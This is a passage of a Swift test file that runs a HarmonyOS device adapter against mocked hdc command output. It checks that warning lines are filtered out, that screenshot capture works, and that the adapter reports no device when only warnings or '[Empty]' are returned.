        let validPNG = Data([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D])
        let warningPrefix = Data("[W][2026-12-17 18:41:31] FreeChannelContinue handle->data is nullptr\n".utf8)
        let mixedMock = MockCommandExecutor { spec in
            if spec.executable == "which" && spec.arguments == ["hdc"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/opt/deveco/bin/hdc\n")
            }
            if spec.executable == "which" && spec.arguments == ["Emulator"] {
                return RuntimeCommandOutput(exitCode: 1, stdoutString: "")
            }
            if spec.executable == "/opt/deveco/bin/hdc" && spec.arguments == ["-v"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "Ver: 3.1.0\n")
            }
            if spec.executable == "hdc" && spec.arguments == ["list", "targets"] {
                return RuntimeCommandOutput(
                    exitCode: 0,
                    stdoutString: "[W][2026-12-17 18:41:31] FreeChannelContinue handle->data is nullptr\n127.0.0.1:5555\n",
                    stderrString: "[W][2026-12-17 18:41:31] stderr noise\n"
                )
            }
            if spec.executable == "hdc" && spec.arguments.contains("file") && spec.arguments.contains("recv") {
                return RuntimeCommandOutput(exitCode: 1, stdoutString: "", stderrString: "fallback to cat")
            }
            if spec.executable == "hdc" && spec.arguments.contains("cat") {
                return RuntimeCommandOutput(exitCode: 0, stdout: warningPrefix + validPNG, stderr: Data())
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }

        let mixedAdapter = HarmonyOSLiveAdapter(executor: mixedMock, emulatorBootWaitMilliseconds: 0)
        let probe = mixedAdapter.probe(host: nil)
        #expect(probe.available == true)
        #expect(probe.devices == ["127.0.0.1:5555"])

        let session = try mixedAdapter.start(options: LiveStartOptions())
        #expect(session.device == "127.0.0.1:5555")

        let tmpOut = FileManager.default.temporaryDirectory
            .appendingPathComponent("faber-harmony-warn-\(UUID().uuidString).png")
        defer { try? FileManager.default.removeItem(at: tmpOut) }
        let cap = try mixedAdapter.capture(outputPath: tmpOut.path, session: session)
        #expect(cap.ok)
        #expect(cap.bytes == validPNG.count)
        let written = try Data(contentsOf: tmpOut)
        #expect(written == validPNG)
        #expect(mixedMock.executedSpecs.contains { $0.executable == "hdc" && $0.arguments.prefix(2) == ["-t", "127.0.0.1:5555"] })

        // 3. Warning-only hdc list targets output must report unavailable and never throw Invalid device identifier
        let warnOnlyMock = MockCommandExecutor { spec in
            if spec.executable == "which" && spec.arguments == ["hdc"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/opt/deveco/bin/hdc\n")
            }
            if spec.executable == "which" && spec.arguments == ["Emulator"] {
                return RuntimeCommandOutput(exitCode: 1, stdoutString: "")
            }
            if spec.executable == "/opt/deveco/bin/hdc" && spec.arguments == ["-v"] {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "Ver: 3.1.0\n")
            }
            if spec.executable == "hdc" && spec.arguments == ["list", "targets"] {
                return RuntimeCommandOutput(
                    exitCode: 0,
                    stdoutString: "[W][2026-12-17 18:41:31] FreeChannelContinue handle->data is nullptr\n[Empty]\n"
                )
            }
            return RuntimeCommandOutput(exitCode: 1)
        }
        let warnOnlyAdapter = HarmonyOSLiveAdapter(executor: warnOnlyMock, emulatorBootWaitMilliseconds: 0)
        let warnOnlyProbe = warnOnlyAdapter.probe(host: nil)
        #expect(warnOnlyProbe.available == false)
        #expect(warnOnlyProbe.devices.isEmpty)
        do {
            _ = try warnOnlyAdapter.start(options: LiveStartOptions())
            Issue.record("Expected start() to fail when hdc list targets only contains warnings/[Empty]")
        } catch {
            #expect(!error.localizedDescription.contains("Invalid device identifier"))
            #expect(error.localizedDescription.contains("No HarmonyOS device connected"))
        }
    }
}
